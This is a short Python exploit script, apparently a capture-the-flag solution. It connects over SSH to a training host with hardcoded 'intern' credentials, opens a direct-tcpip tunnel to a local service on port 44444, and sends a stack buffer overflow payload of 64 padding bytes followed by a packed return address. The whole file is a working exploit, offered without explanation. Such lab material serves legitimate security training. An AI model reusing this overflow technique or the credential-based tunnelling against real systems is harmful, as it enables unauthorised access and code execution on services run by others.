#!/usr/bin/env python3
import paramiko
import socket
import time
import struct
import sys

def connect_ssh(port):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "ecorp.cyber.epitest.eu",
        port,
        "intern",
        "EC0rp1sGr34t"

    )
    return client


def main():
    client = connect_ssh(int(sys.argv[1]))
    transport = client.get_transport()
    channel = transport.open_channel("direct-tcpip", ("127.0.0.1", 44444), ("127.0.0.1", 0))
    channel.settimeout(10)
    time.sleep(1); channel.recv(1024)
    channel.send(b'EPI{redacted}\n')
    time.sleep(3); channel.recv(4096)
    channel.send(b'access protected area ' + b'A'*64 + struct.pack('<I', 0x08049558) + b'\n')
    time.sleep(5)
    print(channel.recv(65536).decode(errors='replace'))
    channel.close()
    client.close()

if __name__ == "__main__":
    main()
